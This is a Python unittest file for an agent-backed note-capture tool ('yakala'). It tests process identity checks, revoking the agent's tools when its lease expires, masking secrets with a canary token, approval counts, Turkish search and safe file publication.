import contextlib
import io
import json
import os
from pathlib import Path
import subprocess
import sys
import tempfile
import time
import unittest
import uuid
from unittest.mock import patch
from v3_package_helpers import inherited_env
import v3_yakala_ajan_test as fixtures
import v3_yakala_ajan_test as ajan_test
from v3_yakala_ajan_test import AgentFiles, yakala
from v3_yakala_helpers import yakala
from v3_yakala_helpers import YakalaCase, yakala
import beyin_v3_sync as sync
import ctypes
from concurrent.futures import ThreadPoolExecutor
from threading import Barrier
import errno
import hashlib
import tomllib
from v3_yakala_ajan_test import AgentFiles, yakala as y
from v3_yakala_helpers import NO_TOOLS, YakalaCase, yakala
import threading
import types
from v3_yakala_windows_test import wait_until
from v3_in_process import install_here, run_here
from v3_package_helpers import isolated_env

# --- from v3_yakala_ajan_lifecycle_test.py ---
yakala, simulated = fixtures.yakala, fixtures.simulated

class AgentProcessIdentityTest(unittest.TestCase):
    def test_current_native_process_identity_is_stable_and_requires_birth(self):
        identity = yakala._agent_process_identity(os.getpid())
        self.assertIsNotNone(identity)
        self.assertEqual(identity['pid'], os.getpid())
        self.assertTrue(yakala._agent_same_process(identity))
        self.assertFalse(yakala._agent_same_process(dict(identity, birth=identity['birth'] + '-old')))
        self.assertFalse(yakala._agent_same_process({'pid': os.getpid()}))

    def test_procfs_start_time_identifies_only_a_live_process(self):
        boot = '00000000-0000-0000-0000-000000000001'
        fields = ' ' + ' '.join(['0'] * 18 + ['998877'] + ['0'] * 3)
        live = {'pid': 123, 'kind': 'linux-starttime', 'birth': '998877', 'boot': boot}
        # Termux reports 'android' since Python 3.13; its kernel serves the same procfs fields.
        for platform in ('linux', 'android'):
            for start, expected in (('123 (odd ) process\n(name)) R', live), ('123 (dead) Z', None)):
                def read(path, **_):
                    return boot if Path(path).name == 'boot_id' else start + fields  # Windows paths use backslashes
                with self.subTest(platform=platform, start=start), simulated('posix', platform), \
                        patch.object(Path, 'read_text', read):
                    self.assertEqual(yakala._agent_process_identity(123), expected)

    def test_native_birth_distinguishes_reused_pids(self):
        def times(handle, created, *_):
            created._obj.value = 987654321
            return 1

        with simulated('nt', 'win32'), patch('ctypes.WinDLL', create=True) as dll:
            kernel = dll.return_value
            kernel.OpenProcess.return_value = 321
            kernel.WaitForSingleObject.return_value = 258
            kernel.GetProcessTimes.side_effect = times
            self.assertEqual(yakala._agent_process_identity(123)['birth'], '987654321')
            kernel.CloseHandle.assert_called_once_with(321)

        def info(pid, flavor, arg, address, size):
            data = address._obj
            data.pid, data.start_sec, data.start_usec = pid, 1700000000, 998877
            return size

        with simulated('posix', 'darwin'), patch('ctypes.CDLL') as lib:
            lib.return_value.proc_pidinfo.side_effect = info
            self.assertEqual(yakala._agent_process_identity(123)['birth'], '1700000000:998877')

    def test_ambiguous_process_ownership_is_distinct_from_exit(self):
        with simulated('posix', 'linux'), patch.object(Path, 'read_text') as stat:
            stat.side_effect = [ProcessLookupError(), PermissionError(), '321 (foreign) R ' + '0 ' * 25]
            self.assertIsNone(yakala._agent_process_identity(123))
            self.assertRaises(PermissionError, yakala._agent_process_identity, 123)
            self.assertRaises(OSError, yakala._agent_process_identity, 123)
        with simulated('nt', 'win32'), patch('ctypes.WinDLL', create=True) as kernel, \
                patch('ctypes.get_last_error', return_value=5, create=True):
            kernel.return_value.OpenProcess.return_value = None
            self.assertRaises(OSError, yakala._agent_process_identity, 123)
        with simulated('posix', 'darwin'), patch('ctypes.CDLL') as library:
            library.return_value.proc_pidinfo.return_value = 128  # incomplete proc_bsdinfo
            self.assertRaises(OSError, yakala._agent_process_identity, 123)

class AgentOrphanRecoveryTest(fixtures.AgentFiles):
    def recover(self, identity, *, identity_lookup=None):
        self.configure()
        _, old, card = self.queued(text='Interrupted ' + uuid.uuid4().hex)
        self.start_tools(old)
        old['agent_pid'] = os.getpid()
        if identity is not None:
            old['agent_identity'] = identity
        self.save_job(old)
        _, next_job, _ = self.queued(text='Next ' + uuid.uuid4().hex)

        with patch.object(yakala, '_agent_process_identity', wraps=yakala._agent_process_identity,
                          side_effect=identity_lookup), patch.object(yakala.os, 'kill') as kill, \
                patch.object(yakala.os, 'killpg', create=True) as killpg:
            self.assertEqual(self.run_worker(), [next_job['id']])
        kill.assert_not_called()
        killpg.assert_not_called()
        recovered = yakala._agent_load_job(self.vault, self.state, old['id'])
        self.assertEqual(recovered['state'], 'approval_required')
        # The terminal state must still revoke tools after process metadata becomes
        # readable again, even while that stored worker generation is live.
        self.assertTrue(yakala._agent_same_process(recovered['worker_identity']))
        self.assertRaisesRegex(ValueError, 'not running', yakala._agent_require_live_job, recovered)
        self.assertEqual(yakala.release_agent_card(self.vault, self.state, card['id'])['status'], 'ajan_karti_serbest')
        return recovered

    def test_stale_legacy_and_unreadable_owners_are_quarantined(self):
        identity = yakala._agent_process_identity(os.getpid())
        self.recover(dict(identity, birth=identity['birth'] + '-old'))
        self.recover(None)
        with patch('time.sleep'):
            for lookup in (PermissionError('denied'), [identity, OSError('unavailable')]):
                job = self.recover(identity, identity_lookup=lookup)
                self.assertTrue(job['result_summary'])

    def test_reconciliation_follows_a_renamed_card_and_ends_for_a_deleted_one(self):
        self.configure()
        _, renamed_job, renamed = self.queued(text='Card renamed while agent was running')
        _, deleted_job, deleted = self.queued(text='Card deleted while agent was running')
        for job in (renamed_job, deleted_job):
            self.save_job(job, state='completed', result_summary='Agent completed successfully.', card_reconcile=True)
        new_path = renamed['path'].with_name('yeni-ad-' + renamed['path'].name)
        renamed['path'].rename(new_path)
        deleted['path'].unlink()
        self.assertEqual(yakala._agent_worker(self.vault, self.state), 0)
        self.assertFalse(yakala._agent_load_job(self.vault, self.state, renamed_job['id']).get('card_reconcile'))
        self.assertEqual(yakala.read_card(new_path)[0].get('durum'), 'islendi')
        orphan = yakala._agent_load_job(self.vault, self.state, deleted_job['id'], check_card=False)
        self.assertFalse(orphan.get('card_reconcile'))

class AgentCommandFiles(fixtures.AgentFiles):
    def cli(self, *argv):
        output = io.StringIO()
        with patch.object(yakala.sys, 'stdout', output):
            self.assertEqual(yakala.main(['--json', *argv], vault=self.vault, state=self.state), 0)
        return json.loads(output.getvalue())

    def worker(self):
        self.assertEqual(yakala.main(['_ajan-worker', '--state', str(self.state)],
                                     vault=self.vault, state=self.state), 0)

    def stop_without_client(self, error=FileNotFoundError('claude')):
        with patch.object(yakala, '_agent_executable', side_effect=error):
            self.worker()

class AgentApprovalCountTest(AgentCommandFiles):
    def waiting(self):
        cards = self.cli('liste', '--durum', 'onay-bekliyor')['kartlar']
        return self.cli('ajan')['onay_bekliyor'], len(cards)

    def test_current_approvals_after_release_resend_and_inbox_move(self):
        self.configure()
        _, _, card = self.queued()
        self.stop_without_client()
        self.assertEqual(self.waiting(), (1, 1))
        self.cli('ajan-serbest', card['id'])
        self.assertEqual(self.waiting(), (0, 0))
        self.assertNotIn('onay', yakala.session_notice(self.vault, self.state))
        self.cli('ajan-gonder', card['id'], '--istek', 'Yeniden özetle.')
        self.stop_without_client()
        self.cli('kur', '--kisayol-yok', '--klasor', 'Notlar/Yakala')
        self.assertEqual(self.cli('ajan')['onay_bekliyor'], 1)

    def test_approval_with_failed_card_write_is_still_counted(self):
        self.configure()
        _, job, card = self.queued()
        real = yakala._agent_update_card
        def locked(vault, job, status, *args, **kwargs):
            if status != 'ajanda':
                raise OSError('simulated file lock')
            return real(vault, job, status, *args, **kwargs)
        with patch.object(yakala, '_agent_update_card', side_effect=locked):
            self.stop_without_client()
        self.assertEqual(yakala._agent_load_job(self.vault, self.state, job['id'])['state'], 'approval_required')
        self.assertEqual({row['id']: row['durum'] for row in self.cli('liste')['kartlar']}[card['id']], 'ajanda')
        status = self.cli('ajan')
        self.assertEqual((status['sirada'], status['calisiyor'], status['onay_bekliyor']), (0, 0, 1))

    def test_approval_count_handles_renames_duplicates_deletions_and_deep_metadata_in_one_scan(self):
        self.configure()
        cards = []
        for index in range(6):
            _, _, card = self.queued(text='Kart ' + str(index))
            self.stop_without_client()
            cards.append(card['path'])
        inbox = cards[0].parent
        for path in cards[:3]:
            path.unlink()
        cards[3].rename(inbox / 'renamed.md')
        cards[4].rename(inbox / 'twin.md')
        (inbox / 'twin-copy.md').write_bytes((inbox / 'twin.md').read_bytes())
        nested = b'baska: ' + b'[' * 100000 + b']' * 100000 + b'\n'
        (inbox / 'other.md').write_bytes(b'---\ntur: "yakala"\najan_isi: ["other"]\n' + nested + b'---\n')
        cards[5].write_bytes(cards[5].read_bytes().replace(b'\n---\n', b'\n' + nested + b'---\n', 1))
        self.assertEqual(self.cli('ajan')['onay_bekliyor'], 2)  # one renamed and one in place

class AgentBridgeLeaseTest(fixtures.AgentBridgeCase):
    def test_worker_pid_reuse_revokes_every_tool(self):
        identity = self.job['worker_identity']
        self.job['worker_identity'] = dict(identity, birth=identity['birth'] + '-old')
        for name, arguments in (
                ('read_note', {'path': 'AGENTS.md'}), ('search_notes', {'query': 'x'}),
                ('fetch_source', {'url': self.job['url']}), ('download', {'url': self.job['url'], 'filename': 'a.mp3'}),
                ('write_note', {'title': 'x', 'content': 'x'}), ('complete', {'status': 'completed', 'summary': 'x'})):
            with self.subTest(name=name), self.assertRaisesRegex(ValueError, 'araclar kapatildi'):
                self.call(name, **arguments)

    def test_expired_lease_closes_bridge_even_if_worker_still_lives(self):
        self.job['runtime_deadline_ns'] = time.monotonic_ns() - 1
        self.assertRaisesRegex(ValueError, 'suresi gecersiz', self.call, 'search_notes', query='x')

    def test_missing_legacy_owner_closes_before_any_capability_is_published(self):
        self.job.pop('worker_identity')
        output = io.StringIO()
        with patch.object(yakala.sys, 'stdout', output), self.assertRaises(ValueError):
            yakala._agent_mcp_main(self.vault, self.state, self.job['id'])
        self.assertEqual(output.getvalue(), '')

    def test_process_metadata_errors_close_bridge(self):
        for error in (PermissionError(5, 'Access denied'), OSError('Process metadata unavailable')):
            with self.subTest(error=type(error).__name__), \
                    patch.object(yakala, '_agent_process_identity', side_effect=error), \
                    self.assertRaisesRegex(ValueError, 'artik dogrulanamiyor'):
                self.call('search_notes', query='x')

    def test_existing_mcp_connection_stops_listing_tools_when_lease_expires(self):
        expired = dict(self.job, runtime_deadline_ns=time.monotonic_ns() - 1)
        with patch.object(yakala, '_agent_load_job', side_effect=[self.job, self.job, expired]):
            code, responses = self.protocol(self.handshake() + [{'jsonrpc': '2.0', 'id': 2, 'method': 'tools/list'}])
        self.assertEqual(code, 1)
        self.assertIn('capabilities', responses[0]['result'])
        self.assertEqual(responses[1]['error']['code'], -32000)
        self.assertNotIn('tools', responses[1].get('result', {}))

class AgentLateReconcileTest(AgentCommandFiles):
    def durum(self, card_id):
        return {row['id']: row['durum'] for row in self.cli('liste')['kartlar']}[card_id]

    def test_late_reconcile_cannot_overwrite_the_users_next_action(self):
        self.configure()
        for action, error, ended in (('approve', FileNotFoundError('claude'), 'onay-bekliyor'),
                                     ('finish', RuntimeError('exit 1'), 'hata'), ('retry', RuntimeError('exit 1'), 'hata')):
            with self.subTest(action=action):
                _, job, card = self.queued(text='Kart ' + action)
                with self.reconcile_flag_stays():
                    self.stop_without_client(error)
                self.assertEqual(self.durum(card['id']), ended)
                self.assertTrue(yakala._agent_load_job(self.vault, self.state, job['id'])['card_reconcile'])
                if action != 'finish':
                    self.cli('ajan-serbest', card['id'])
                    offline = patch.object(yakala, 'extract', side_effect=OSError('offline'))
                    with offline if action == 'retry' else contextlib.nullcontext():
                        self.cli('isle', card['id'])
                if action != 'retry':
                    self.cli('bitti', card['id'])
                self.assertEqual(self.durum(card['id']), 'hata' if action == 'retry' else 'islendi')
                before = card['path'].read_bytes()
                with patch.object(yakala, '_agent_notify') as notify:
                    self.worker()
                notify.assert_not_called()
                self.assertEqual(card['path'].read_bytes(), before)
                self.assertFalse(yakala._agent_load_job(self.vault, self.state, job['id'])['card_reconcile'])

    def test_queued_job_whose_card_was_reset_by_hand_still_starts(self):
        # The ajanda-only rule is for results. Claiming a queued job keeps the base owner check,
        # so one hand-edited card does not leave its job `running` and stop the queue.
        self.configure()
        _, job, card = self.queued(text='Kart elle sifirlandi')
        current = yakala.find_card(self.vault, card['id'], self.state)
        current['meta']['durum'] = 'bekliyor'
        yakala.write_card(current['path'], current['meta'], current['body'])
        self.stop_without_client()
        self.assertEqual(yakala._agent_load_job(self.vault, self.state, job['id'])['state'], 'approval_required')
        self.assertEqual(self.durum(card['id']), 'onay-bekliyor')

@unittest.skipIf(os.name == 'nt', 'POSIX guardian integration; Windows uses its native Job Object.')
class AgentPosixGuardianTest(unittest.TestCase):
    def setUp(self):
        self.folder = Path(self.enterContext(tempfile.TemporaryDirectory(prefix='yakala-guardian-')))

    def wait_for(self, predicate, timeout=60):
        from v3_yakala_windows_test import wait_until
        self.assertTrue(wait_until(predicate, timeout))

    def child_command(self):
        ids = self.folder / 'child-pids.json'
        child = ('import os,sys,json,time,subprocess; from pathlib import Path; '
                 'child=subprocess.Popen([sys.executable,"-c","import time; time.sleep(300)"]); '
                 # Renamed into place: a waiter that sees the file must never read half of it.
                 'part=Path(sys.argv[1]+".part"); part.write_text(json.dumps([os.getpid(),child.pid])); '
                 'os.replace(part, sys.argv[1]); time.sleep(300)')
        return [sys.executable, '-c', child, str(ids)], ids

    def assert_children_stopped(self, ids):
        pids = json.loads(ids.read_text())
        self.wait_for(lambda: all(yakala._agent_process_identity(pid) is None for pid in pids))

    def guard(self, command, seconds):
        owned = yakala._AgentPosixProcess(command, deadline_ns=time.monotonic_ns() + seconds * 1000000000,
                                          stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL,
                                          stderr=subprocess.DEVNULL, close_fds=True)
        self.addCleanup(owned.close)
        return owned

    def test_independent_deadline_stops_cli_and_grandchild(self):
        command, ids = self.child_command()
        for seconds in (1, 5):  # retry only when CI hadn't even started the child in time
            owned = self.guard(command, seconds)
            owned.process.wait(timeout=60)
            if ids.is_file():
                break
        self.assertTrue(ids.is_file())
        self.assertRaises(TimeoutError, owned.result_code)
        self.assert_children_stopped(ids)

    def test_expired_guardian_never_starts_the_cli(self):
        marker = self.folder / 'must-not-start'
        command = [sys.executable, '-c', 'from pathlib import Path; import sys; Path(sys.argv[1]).touch()', str(marker)]
        owned = self.guard(command, seconds=-1)
        owned.process.wait(timeout=60)
        self.assertRaises(TimeoutError, owned.result_code)
        self.assertFalse(marker.exists())

    def test_successful_cli_exit_code_is_preserved_and_group_is_reaped(self):
        command, ids = self.child_command()
        command[2] = command[2].removesuffix('time.sleep(300)') + 'raise SystemExit(7)'
        owned = self.guard(command, seconds=60)
        owned.process.wait(timeout=60)
        self.assertEqual(owned.result_code(), 7)
        self.assert_children_stopped(ids)

    def test_worker_sigkill_closes_guardian_cli_and_grandchild_without_pid_signal(self):
        command, ids = self.child_command()
        guardian = self.folder / 'guardian.json'
        worker_code = '''
import json,os,sys,time
from pathlib import Path
sys.path.insert(0,sys.argv[1])
import beyin_v3_yakala as y
# Past every wait below: only the worker's death may end the guardian.
owned=y._AgentPosixProcess(json.loads(sys.argv[2]),deadline_ns=time.monotonic_ns()+300000000000,
                         stdin=y.subprocess.DEVNULL,stdout=y.subprocess.DEVNULL,
                         stderr=y.subprocess.DEVNULL,close_fds=True)
part=Path(sys.argv[3]+'.part')
part.write_text(json.dumps(y._agent_process_identity(owned.process.pid)))
os.replace(part,sys.argv[3])
time.sleep(300)
'''
        worker = subprocess.Popen([sys.executable, '-c', worker_code, str(fixtures.SCRIPTS),
                                   json.dumps(command), str(guardian)], stdin=subprocess.DEVNULL,
                                  stdout=subprocess.DEVNULL, stderr=subprocess.PIPE, close_fds=True,
                                  env=inherited_env())
        def close_worker():
            if worker.poll() is None:
                worker.kill()
            worker.wait(timeout=5)
            worker.stderr.close()
        self.addCleanup(close_worker)
        self.wait_for(lambda: ids.is_file() and guardian.is_file())
        identity = json.loads(guardian.read_text())
        self.assertTrue(yakala._agent_same_process(identity))
        worker.kill()  # Only the Popen we just created, never a durable PID.
        worker.wait(timeout=5)
        self.wait_for(lambda: not yakala._agent_same_process(identity))
        self.assert_children_stopped(ids)

# --- from v3_yakala_ajan_listener_test.py ---
class AgentBreakawayRefusalTest(AgentFiles):
    def test_only_windows_breakaway_denial_points_to_refreshing_the_listener(self):
        denied = OSError(13, 'Access is denied')
        denied.winerror = 5
        self.configure()
        for error in (denied, PermissionError(13, 'denied'), FileNotFoundError()):
            self.spawned.side_effect = error
            text = 'İncelenecek metin ' + type(error).__name__
            result, job, _ = self.queued(text=text)
            card = yakala.find_card(self.vault, job['card_id'], self.state)
            self.assertEqual((result['status'], job['state'], card['meta']['durum']),
                             ('ajan_baslatilamadi', 'failed', 'hata'))
            for msg in (result['hata'], card['meta']['ajan_notu']):
                self.assertEqual('yakala kur' in msg, error is denied)
            self.assertIn(text, card['body'])

class AgentDisabledShortcutTest(AgentFiles):
    popup = ajan_test.AgentPopupTest.popup  # the fake Tk popup, without re-running that class's tests

    def test_disabled_hint_only_before_close(self):
        ctrl, esc = '<Control-Return>', '<Escape>'
        for first, second in ((ctrl, esc), (esc, ctrl)):
            result, root = self.popup([('type', 'Bu yalnızca yazılan metin.'), ('key', first), ('key', second)])
            self.assertEqual((result['status'], root.key_results[ctrl]), ('vazgecildi', 'break'))
            labels = [item.get('text') for item in root.canvas.items.values()]
            self.assertEqual(any('Ajan kapalı' in (s or '') for s in labels), first == ctrl)
            self.assertEqual(yakala.pending(self.vault, self.state), 0)
            self.spawned.assert_not_called()

# --- from v3_yakala_ajan_consent_test.py ---
class SkillConsentTest(unittest.TestCase):
    def test_requires_explicit_permission_for_each_action(self):
        skill = ' '.join(yakala.SKILL_MD.split())
        for instruction in ('yalniz kullanici acikca isterse', 'kendiliginden `--ajan`', '`ajan-gonder`',
                            '`ajan-toplu --gonder --plan`', '`--ses-isle`', '`--tani-servise-gonder`',
                            'kullanici istemeden bunlari calistirma', 'onizlemeyi kullaniciya goster'):
            self.assertIn(instruction, skill)

# --- from v3_yakala_ajan_search_test.py ---
class AgentTurkishSearchTest(YakalaCase):
    def test_dotted_and_dotless_i_and_snippet_offsets(self):
        (self.vault / 'knowledge').mkdir()
        (self.vault / 'knowledge' / 'şehir.md').write_text(
            '# Şehir\n\nİstanbul toplantısında KALDIK; Müşteri Arşiv notu ıhlamur.\n', encoding='utf-8')
        for query in ('istanbul', 'İSTANBUL', 'kaldık', 'IHLAMUR', 'ŞEHİR', 'MÜŞTERİ ARŞİV'):
            with self.subTest(query=query):
                result = yakala._agent_note_search(self.vault, query, self.state)
                self.assertEqual([m['path'] for m in result['matches']], ['knowledge/şehir.md'])
        (self.vault / 'knowledge' / 'uzun.md').write_text('İ' * 200 + ' hedefkelime sonu\n', encoding='utf-8')
        match = yakala._agent_note_search(self.vault, 'hedefkelime', self.state)['matches'][0]
        self.assertEqual(match['path'], 'knowledge/uzun.md')
        self.assertIn('hedefkelime', match['snippet'])

    def test_each_note_is_parsed_once_for_visibility_and_trust(self):
        for name, header in (('bir', 'visibility: internal'), ('iki', 'trusted: n'), ('uc', 'tags: [gizli]'),
                             ('dort', 'kaynak_guveni: guvenilmeyen')):
            (self.vault / (name + '.md')).write_text('---\n' + header + '\n---\nÇınar\n', encoding='utf-8')
        with patch.object(sync, 'parse', wraps=sync.parse) as parse:
            found = yakala._agent_note_search(self.vault, 'çınar', self.state)
        self.assertEqual({row['path']: row['source_trust'] for row in found['matches']},
                         {'bir.md': 'vault-data', 'iki.md': 'untrusted', 'dort.md': 'untrusted'})
        self.assertLessEqual(parse.call_count, 4)

    def test_secret_filter_masks_read_note_and_search_notes_and_fails_closed(self):
        import json
        gh_pat = 'ghp_' + 'A1b2C3d4E5f6G7h8I9j0K1l2M3n4O5p6Q7r8'
        custom = 'OZEL_KANARYA_ANAHTARI_9988'
        (self.vault / 'not.md').write_text(
            f'# Not\n\nNormal konu.\nGitHub: {gh_pat}\nOzel: {custom}\n', encoding='utf-8')
        self.state.mkdir(parents=True, exist_ok=True)
        (self.state / 'secret-patterns.txt').write_text(custom + '\n', encoding='utf-8')
        yakala.configure_agent(self.vault, self.state, 'claude')
        saved = yakala.capture(self.vault, text='Kart metni', why='Incele', state=self.state)
        with patch.object(yakala, '_agent_spawn_worker'):
            queued = yakala.enqueue_agent(self.vault, self.state, saved['id'], 'Incele')
        job = yakala._agent_load_job(self.vault, self.state, queued['job_id'])
        yakala._agent_save_job(self.vault, self.state, job, state='running')
        yakala._agent_prepare_runtime(self.vault, self.state, job)

        # Negative control: default secret_filter=False keeps note text readable untouched.
        raw_read = yakala._agent_dispatch_tool(self.vault, self.state, job['id'], 'read_note', {'path': 'not.md'})
        self.assertIn(gh_pat, raw_read['text'])
        self.assertEqual([m['path'] for m in yakala._agent_note_search(self.vault, custom, self.state)['matches']],
                         ['not.md'])

        # Enabled secret_filter masks read_note and search_notes snippets and blocks searching by secret value.
        (self.vault / '.beyin-preferences.json').write_text(json.dumps({'secret_filter': True}), encoding='utf-8')
        masked_read = yakala._agent_dispatch_tool(self.vault, self.state, job['id'], 'read_note', {'path': 'not.md'})
        self.assertNotIn(gh_pat, masked_read['text'])
        self.assertNotIn(custom, masked_read['text'])
        self.assertIn('[REDACTED]', masked_read['text'])
        self.assertEqual(yakala._agent_note_search(self.vault, gh_pat, self.state)['matches'], [])
        self.assertEqual(yakala._agent_note_search(self.vault, custom, self.state)['matches'], [])
        found = yakala._agent_note_search(self.vault, 'Normal konu', self.state)['matches']
        self.assertEqual([m['path'] for m in found], ['not.md'])
        self.assertNotIn(gh_pat, found[0]['snippet'])
        self.assertNotIn(custom, found[0]['snippet'])
        self.assertIn('[REDACTED]', found[0]['snippet'])

        # Unreadable preferences fail closed and still mask secrets.
        (self.vault / '.beyin-preferences.json').write_text('{broken', encoding='utf-8')
        closed_read = yakala._agent_dispatch_tool(self.vault, self.state, job['id'], 'read_note', {'path': 'not.md'})
        self.assertNotIn(gh_pat, closed_read['text'])
        self.assertNotIn(custom, closed_read['text'])

        # Damaged secret-patterns.txt fails closed rather than leaking raw text.
        (self.vault / '.beyin-preferences.json').write_text(json.dumps({'secret_filter': True}), encoding='utf-8')
        (self.state / 'secret-patterns.txt').write_bytes(b'\xff\xfeinvalid')
        with self.assertRaises(ValueError):
            yakala._agent_dispatch_tool(self.vault, self.state, job['id'], 'read_note', {'path': 'not.md'})
        with self.assertRaises(ValueError):
            yakala._agent_note_search(self.vault, 'Normal konu', self.state)

# --- from v3_yakala_ajan_storage_review_test.py ---
class StorageFiles(YakalaCase):
    def setUp(self):
        self.base = Path(self.enterContext(tempfile.TemporaryDirectory(prefix='yakala-storage-review-'))).resolve()
        self.vault = self.base / 'Ornek Beyin'
        self.vault.mkdir()
        self.state, self.local_state = self.base / 'selected-state', self.base / 'default-state'
        self.enterContext(patch.object(yakala, 'default_state', return_value=self.local_state))

    def note(self, relative, body='Ordinary text'):
        path = self.vault / relative
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text(body, encoding='utf-8', newline='')
        return path

    def saved_job(self, job):
        folder = yakala._agent_job_dir(self.vault, self.state, job['id'])
        return json.loads((folder / 'job.json').read_text(encoding='utf-8'))

    def job(self, url='https://example.com/source'):
        result = yakala.capture(self.vault, url=url, state=self.state)
        return {'id': str(uuid.uuid4()), 'card_id': result['id'], 'card_path': result['path'],
                'state': 'running', 'client': 'claude', 'url': url,
                'config': dict(yakala._agent_defaults(self.vault), client='claude',
                               downloads_dir=str(self.base / 'Downloads'))}

class PublicationFallbackTest(StorageFiles):
    def no_links(self):
        return patch.object(yakala.os, 'link', side_effect=OSError(errno.ENOTSUP, 'No hard links'))

    def test_destination_created_during_fallback_is_not_replaced(self):
        target = self.vault / 'racing.md'
        rename = yakala._agent_rename_noreplace
        def competing_writer(source, destination):
            with destination.open('xb') as output:
                output.write(b'OTHER WRITER')
            return rename(source, destination)
        with self.no_links(), patch.object(yakala, '_agent_rename_noreplace', side_effect=competing_writer):
            self.assertRaises(FileExistsError, yakala._agent_create_bytes, target, b'agent result')
        with self.no_links(), self.assertRaises(FileExistsError):
            yakala._agent_create_bytes(target, b'retry')
        self.assertEqual((target.read_bytes(), list(self.vault.glob('.ajan-new-*'))), (b'OTHER WRITER', []))

    def test_existing_directory_is_not_replaced(self):
        target = self.vault / 'existing'
        target.mkdir()
        (target / 'keep.txt').write_bytes(b'KEEP')
        with self.no_links(), self.assertRaises(OSError):
            yakala._agent_create_bytes(target, b'agent result')
        self.assertEqual((target / 'keep.txt').read_bytes(), b'KEEP')

    def test_symlink_target_and_linked_parent_are_refused(self):
        outside = self.base / 'outside'
        outside.mkdir()
        target = outside / 'keep.md'
        target.write_bytes(b'OUTSIDE')
        self.link(self.vault / 'link.md', target)
        self.link(self.vault / 'linked-dir', outside, folder=True)
        with self.no_links():
            for path in (self.vault / 'link.md', self.vault / 'linked-dir/new.md'):
                with self.subTest(path=path), self.assertRaises(ValueError):
                    yakala._agent_create_bytes(path, b'agent result')
        self.assertEqual(target.read_bytes(), b'OUTSIDE')
        self.assertFalse((outside / 'new.md').exists())

    def test_failed_publication_never_leaves_a_partial_result_or_stage(self):
        for failure in (patch.object(os, 'fsync', side_effect=OSError(errno.ENOSPC, 'disk full')),
                        patch.object(yakala, '_agent_rename_noreplace', side_effect=OSError(errno.ENOTSUP, 'rename'))):
            with self.no_links(), failure, self.assertRaises(OSError):
                yakala._agent_create_bytes(self.vault / 'result.json', b'partial result')
            self.assertEqual(list(self.vault.iterdir()), [])

    def test_permission_failure_is_not_treated_as_filesystem_capability_failure(self):
        with patch.object(yakala.os, 'link', side_effect=PermissionError(errno.EACCES, 'Denied')), \
                patch.object(yakala, '_agent_rename_noreplace') as rename:
            self.assertRaises(PermissionError, yakala._agent_create_bytes, self.vault / 'result.json', b'data')
        rename.assert_not_called()
        self.assertEqual(list(self.vault.iterdir()), [])  # neither a partial result nor its stage

    def test_changed_stage_is_not_published_or_removed_as_our_private_file(self):
        target = self.vault / 'result.json'
        replaced = []
        def swap(source, destination, **options):
            source.rename(source.with_suffix('.owned'))  # Retain the inode to preclude reuse.
            source.write_bytes(b'REPLACEMENT OWNED BY ANOTHER WRITER')
            replaced.append(source)
            raise OSError(errno.ENOTSUP, 'No links')
        with patch.object(yakala.os, 'link', side_effect=swap):
            with self.assertRaisesRegex(ValueError, 'Gecici yayin dosyasi degisti'):
                yakala._agent_create_bytes(target, b'original result')
        self.assertFalse(target.exists())
        self.assertEqual(replaced[0].read_bytes(), b'REPLACEMENT OWNED BY ANOTHER WRITER')

    def test_windows_publication_never_replaces(self):
        source, target = self.vault / 'stage', self.vault / 'user'
        with patch.object(sys, 'platform', 'win32'), patch.object(yakala, 'os') as win:
            win.name = 'nt'
            yakala._agent_rename_noreplace(source, target)
            win.rename.assert_called_once_with(source, target)

    def test_mac_publication_requires_exclusive_rename(self):
        source, target = self.vault / 'stage', self.vault / 'user'
        with patch.object(sys, 'platform', 'darwin'), patch.object(ctypes, 'CDLL') as lib:
            rename = lib.return_value.renamex_np
            rename.return_value = 0
            yakala._agent_rename_noreplace(source, target)
            rename.assert_called_once_with(os.fsencode(source), os.fsencode(target), 4)

    def test_missing_native_symbol_does_not_fall_back_to_overwriting_rename(self):
        with patch.object(sys, 'platform', 'linux'), patch.object(ctypes, 'CDLL', return_value=object()), \
                patch.object(yakala.os, 'replace') as replace, patch.object(yakala.os, 'rename') as rename:
            self.assertRaises(OSError, yakala._agent_rename_noreplace, self.vault / 'source', self.vault / 'target')
        replace.assert_not_called()
        rename.assert_not_called()

    def test_only_one_concurrent_publication_wins_without_hard_links(self):
        gate = Barrier(2, timeout=15)
        target = self.vault / 'winner.md'
        def publish(value):
            gate.wait()
            try:
                yakala._agent_create_bytes(target, value)
            except FileExistsError:
                return False
            return True

        values = [b'A' * 200000, b'B' * 200000]
        with self.no_links(), ThreadPoolExecutor(2) as pool:
            result = list(pool.map(publish, values))
        self.assertCountEqual(result, [False, True])
        self.assertEqual(target.read_bytes(), values[result.index(True)])
        self.assertEqual(list(self.vault.glob('.ajan-new-*')), [])

class CaptureStoreScopeTest(StorageFiles):
    def assert_private(self, relative, canary):
        self.assertRaises(ValueError, yakala._agent_safe_note, self.vault, relative, state=self.state)
        self.assertEqual(yakala._agent_note_search(self.vault, canary, self.state)['matches'], [])

    def test_unrelated_case_variants_of_dosyalar_are_readable_and_searchable(self):
        job = self.job()
        self.note('knowledge/example.md', '---\ntitle: example\n---\nExample:\ntur: yakala\n')
        self.note('knowledge/DOSYALAR/.gitignore', '*.tmp\n')
        for relative in ('Dosyalar/ordinary.md', 'knowledge/DOSYALAR/plan.md', 'projects/Dosyalar/notes/idea.md'):
            self.note(relative, 'NORMAL_FOLDER_CANARY')
            safe = yakala._agent_safe_note(self.vault, relative, job, state=self.state)
            self.assertEqual(yakala._agent_read_note(safe), 'NORMAL_FOLDER_CANARY')
        matches = yakala._agent_note_search(self.vault, 'NORMAL_FOLDER_CANARY', self.state)['matches']
        self.assertEqual(len(matches), 3)

    def test_custom_configured_store_is_protected_before_first_card_commit(self):
        self.state.mkdir()
        (self.state / 'yakala.json').write_text(json.dumps({'klasor': 'work/collect'}))
        path = 'work/collect/DOSYALAR/copied.md'
        self.note(path, 'COPY_IN_PROGRESS_CANARY')
        self.assert_private(path, 'COPY_IN_PROGRESS_CANARY')

    def test_historical_moved_store_stays_private_after_inbox_change(self):
        job = self.job()
        parent = (self.vault / job['card_path']).parent
        self.note((parent.relative_to(self.vault) / 'dosyalar/nested/private.md').as_posix(), 'OLD_STORE_CANARY')
        moved = self.vault / 'old-collection'
        parent.rename(moved)
        self.state.mkdir(parents=True, exist_ok=True)
        (self.state / 'yakala.json').write_text(json.dumps({'klasor': 'current-collection'}))
        (self.vault / 'current-collection').mkdir()
        self.assertFalse((moved / 'dosyalar/.gitignore').exists())
